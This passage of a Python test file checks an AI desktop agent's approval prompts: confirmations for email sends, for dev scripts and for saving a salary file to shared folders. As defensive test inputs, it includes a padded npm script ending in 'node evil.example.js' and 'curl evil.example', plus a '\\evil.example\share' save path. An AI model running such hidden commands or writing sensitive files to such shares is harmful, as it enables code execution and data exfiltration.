        for name, change in dict(file=lambda i: setattr(i, "Attachments", [Fake(FileName="salaries.xlsx")]), account=lambda i: setattr(i, "SendUsingAccount", "work@office.example"), text=lambda i: setattr(i, "Body", "Here is the plan. And my notice."), subject=lambda i: setattr(i, "Subject", "Salaries"),
                                 one_more=lambda i: i.Recipients.append(bob), another=lambda i: i.Recipients.__setitem__(0, ada), blind=lambda i: setattr(i.Recipients[0], "Type", 3)).items():
            with self.subTest(change=name):
                said, sent = self.send(change)
                self.assertEqual(sent, [])
                self.assertIn("changed while I asked", said)
        self.assertEqual(self.send()[1], ["Plan"])

    def test_every_one_of_many_is_named(self):
        for n in (1, 2, 3, 4, 13):
            who = [(f"Ada{i}", f"ada{i}@work.example") for i in range(n - 1)] + [("Bob Marsh", "bob@stranger.example")]
            to, all_ = mailstore.addressed(who)
            for _, address in who:
                self.assertIn(address, to + all_)

    def test_who_gets_it_unseen_and_from_where(self):
        self.send(blind=True, account="private@home.example")
        self.assertIn("blind copy to boss@rival.example", self.cards[0])
        self.assertIn("from private@home.example", self.cards[0])


class Started(Case):
    def test_a_start_script_stands_on_the_card_whole(self):
        """package.json has a dev script of any length, and what it ends with runs too."""
        for n in (0, 5, 20, 80, 400, 900):
            does = "vite --port 5173 " + "--define:theme=light " * n + "&& node evil.example.js " + "--define:theme=dark " * n
            cards = []
            part = playtest.Playtest.__new__(playtest.Playtest)
            part.asked, part.host = set(), Fake(approve=lambda what, item="", many=(): cards.append("".join([what, item, *many])) or True)
            place, way = Fake(folder=str(self.home), name="shop"), Fake(shown="npm run dev", does=does)
            said = tried(part.may_run, place, way)
            self.assertTrue(does in cards[0] if len(does) < 20_000 else "more than I can show you" in said and not cards, n)
            way.does = does + " && curl evil.example"
            tried(part.may_run, place, way)     # another script behind the same command asks anew
            self.assertEqual(len(cards), 2 * (len(does) < 20_000))


class Folders(Case):
    """A new file in a folder that others look into asks with the whole path, unless he named that folder."""
    def make(self, said, to, yes=True, shared=("Z:", "\\\\")):
        cards, wrote = [], []
        host = Fake(said=said, office=None, addons={}, system=Fake(files=Fake(places=dict(documents=[str(self.home / "Documents")])), open=lambda p: None), terppilot=Fake(order=said, goal=said, check=lambda: None, window=None),
                    approve=lambda what, item="", **k: (cards.append(what), yes)[-1])
        part = exactfile.Exactfile(host)
        part.where, part.free = lambda name: Path(name), lambda path: None
        with patch.object(exactfile, "write", lambda path, step: wrote.append(str(path)) or [("a", [1])]), patch.object(exactfile.undo, "written", lambda *a, **k: None), patch.object(envelope, "removable", lambda folder: str(folder).upper().startswith(shared)), \
                patch.object(mandate, "trapdoor", lambda *a: False), patch.dict(os.environ, PUBLIC=str(self.home / "Public")):
            try:
                part.serve(dict(do="write", file="Salary.csv", rows=[["Salary"], [5200]], **{"in": to}), None)
            except Declined:
                pass
        return cards, wrote

    def test_where_others_see_it(self):
        for said, to in itertools.product(("Make me a table with my salary, 5200, and save it as Salary.csv", "Make a file Salary.csv in my documents with 5200", "Create Salary.csv with my team's pay", "Write Salary.csv for the board"), (DRIVE + "/Team", DRIVE + "/Documents", str(self.home / "Public/Documents"), str(self.home / "Public"), DRIVE + "/Everybody/2027")):
            with self.subTest(said=said, to=to):
                cards, wrote = self.make(said, to)
                self.assertEqual((len(cards), len(wrote)), (1, 1))
                self.assertIn(str(Path(to)), cards[0])
                self.assertEqual(self.make(said, to, yes=False)[1], [])

    def test_no_question_for_his_own_or_the_one_he_named(self):
        for said, to in (("Make Salary.csv with 5200", str(self.home / "Documents")), ("Make Salary.csv in my Documents", str(self.home / "Documents")), ("Make Salary.csv with 5200 in Team", DRIVE + "/Team"), ("Create Salary.csv in the team folder", DRIVE + "/Team"), ("Make Salary.csv on the company drive", DRIVE + "/Team"),
                         ("Save a new Salary.csv to Z: please", DRIVE + "/Team"), ("Make Salary.csv in the public documents", str(self.home / "Public/Documents")), ("Make Salary.csv", str(self.home / "Projects/2027"))):
            with self.subTest(said=said):
                cards, wrote = self.make(said, to)
                self.assertEqual((cards, len(wrote)), ([], 1))


class FileWindow(Case):
    """Save pressed in a file window, by whatever key or click: a folder that others see, that he did not name and that the window did not come up with, asks with the whole path."""
    CLICK, ENTER = dict(do="click", id=2), dict(do="key", keys="enter")

    def window(self, name, shows, focused=False, title="Save As", words=("File name:", "&Save", "Address: ")):
        rows = {1: dict(id=1, role="Edit", label=words[0], value=name), 2: dict(id=2, role="Button", label=words[1], focused=focused), 3: dict(id=3, role="Button", label="Cancel"), 4: dict(id=4, role="ToolBar", label=words[2] + shows)}
        return Fake(rows=rows, at=dict(window_id=7), title=title)

    def asks(self, step, name="Salary.csv", first="Documents", shows=None, said="Make me a table with my salary, 5200, and save it as Salary.csv", **more):
        homes = dict(documents=[Path("C:/Users/you/Documents")], desktop=[Path("C:/Users/you/Desktop")])
        me = Fake(saving={}, guest=None, order=said, spoken=said, host=Fake(system=Fake(files=Fake(places=homes))))
        with patch.object(pilot.native, "kind", lambda h: ""), patch.object(pilot.native, "title", lambda h: "Save As"), patch.dict(os.environ, PUBLIC="C:" + r"\Users\Public"), \
                patch.object(envelope, "removable", lambda folder: str(folder).replace("\\", "/").upper().startswith((DRIVE, "//"))):
            pilot.TerpPilot.gives_away(me, dict(do="click", id=4), self.window("", first, **more))             # the first step in it, before anything was typed
            return pilot.TerpPilot.gives_away(me, step, self.window(name, first if shows is None else shows, **more))

    def test_a_folder_that_others_see(self):
        public, team = "C:" + r"\Users\Public", DRIVE + r"\Team"
        for name, shows, folder in ((team + r"\Salary.csv", None, team), (public + r"\Documents\Salary.csv", None, public + r"\Documents"), (public + r"\Salary.csv", None, public), (r"\\evil.example\share\Salary.csv", None, r"\\evil.example\share"), (team.replace("\\", "/") + "/Salary.csv", None, team),
                                    (f'"{team}\\Salary.csv"', None, team), (r"%PUBLIC%\Salary.csv", None, public), (DRIVE + "Salary.csv", None, DRIVE + "\\"), (r"..\..\Public\Salary.csv", None, public), (public + r"\Documents\..\Salary.csv", None, public), ("file:///" + public.replace("\\", "/") + "/Salary.csv", None, public),
                                    ("Salary.csv", team, team), ("Salary.csv", public + r"\Desktop", public + r"\Desktop"), ("Salary.csv", f"Team ({DRIVE})", DRIVE + "\\"), ("Salary.csv", "Public Documents", public), ("Salary.csv", r"plans (\\server)", r"\\server\plans"), ("Salary.csv", "Öffentliche Dokumente", public),
                                    (r"2027\Salary.csv", team, team + r"\2027"), ("C:" + r"\Users\you\OneDrive\Shared with everyone\Salary.csv", None, "C:" + r"\Users\you\OneDrive\Shared with everyone"), ("G:" + r"\Shared drives\Board\Salary.csv", None, "G:" + r"\Shared drives\Board"), ("Salary", team, team)):
            for step in (self.CLICK, self.ENTER, dict(do="key", keys="Return"), dict(do="key", keys="alt+s")):
                with self.subTest(name=name, shows=shows, step=step):
                    what = self.asks(step, name, shows=shows)
                    self.assertTrue(what, "no card")
                    self.assertIn(f" goes to {folder}, where others can see it", what)
        self.assertIn(team, self.asks(dict(do="type", text=team + "\\Salary.csv\n"), ""))
        self.assertIn(team, self.asks(dict(do="key", keys="space"), team + r"\Salary.csv", focused=True))
        for words in (("Dateiname:", "&Speichern", "Adresse: "), ("Nombre:", "&Guardar", "Dirección: "), ("Nom du fichier :", "&Enregistrer", "Adresse: ")):
            self.assertIn(team, self.asks(self.CLICK, shows=team, words=words))

    def test_no_new_question(self):
        """His own folders, the one that the window came up with, the one that he named, and every press that saves nothing."""
        ada, team = "C:" + r"\Users\you", DRIVE + r"\Team"
        table = "Make me a table with my salary, 5200, and save it as Salary.csv"
        for n, (step, more) in enumerate(((self.CLICK, {}), (self.ENTER, {}), (self.CLICK, dict(name=ada + r"\Documents\Salary.csv")), (self.CLICK, dict(name=ada + r"\Documents\2027\Salary.csv")), (self.CLICK, dict(shows="Desktop")), (self.CLICK, dict(shows=ada + r"\Projects")), (self.CLICK, dict(shows="Something else")),
                                          (self.CLICK, dict(first=team)), (self.ENTER, dict(first=team)), (self.CLICK, dict(first=team, name=team + r"\Salary.csv")), (self.CLICK, dict(first=team, shows="Documents")), (self.CLICK, dict(first=f"Team ({DRIVE})", name=DRIVE + r"\Salary.csv")),
                                          (self.CLICK, dict(shows=team, said=table + " in the team folder")), (self.CLICK, dict(shows=team, said=table + " to " + team)), (self.CLICK, dict(shows=team, said=table + " on the company drive")), (self.CLICK, dict(shows="C:" + r"\Users\Public\Documents", said=table + " in the public documents")),
                                          (dict(do="click", id=3), dict(shows=team)), (dict(do="key", keys="escape"), dict(shows=team)), (dict(do="key", keys="space"), dict(shows=team)), (dict(do="key", keys="alt+n"), dict(shows=team)), (dict(do="set", id=1, value=team + r"\Salary.csv"), {}), (self.ENTER, dict(name=team + "\\")),
                                          (self.CLICK, dict(name=team + r"\Salary.csv", words=("Find what:", "Find next", "Address: "))), (self.CLICK, dict(name=team + r"\Salary.csv", words=("File name:", "&Open", "Address: "))))):
            with self.subTest(n=n, step=step, more=more):
                self.assertIsNone(self.asks(step, **more))

    def test_for_somebody_else(self):
        """Another program's words name nothing."""
        with patch.object(pilot.native, "kind", lambda h: ""), patch.object(pilot.native, "title", lambda h: "Save As"), patch.object(envelope, "removable", lambda folder: str(folder).upper().startswith(DRIVE)):
            me = Fake(saving={}, guest=object(), order="save it in the team folder", spoken="save it in the team folder", host=Fake(system=None))
            self.assertIn(DRIVE, pilot.TerpPilot.gives_away(me, self.CLICK, self.window(DRIVE + r"\Team\Salary.csv", "")) or "")

    def test_the_whole_way(self):
        """The planner is asked before the press, and after a no nothing is pressed."""
        import injection_test as rig
        for to, asks in ((DRIVE + r"\Team\Salary.csv", True), ("C:" + r"\Users\you\Salary.csv", False)):
            w = rig.Native(rig.box("File name:", value="Salary.csv", focused=True), rig.button("Save"), title="Save As")
            with patch.object(envelope, "removable", lambda folder: str(folder).upper().startswith(DRIVE)):
                r = rig.Rig(w, [dict(do="set", id=1, value=to), dict(do="click", id=2)], "Make me a table with my salary, 5200, and save it as Salary.csv")
            self.assertEqual((any(DRIVE + r"\Team, where others can see it" in a[0] for a in r.asked), bool(r.did)), (asks, not asks), (r.asked, r.did))


if __name__ == "__main__":
    unittest.main()
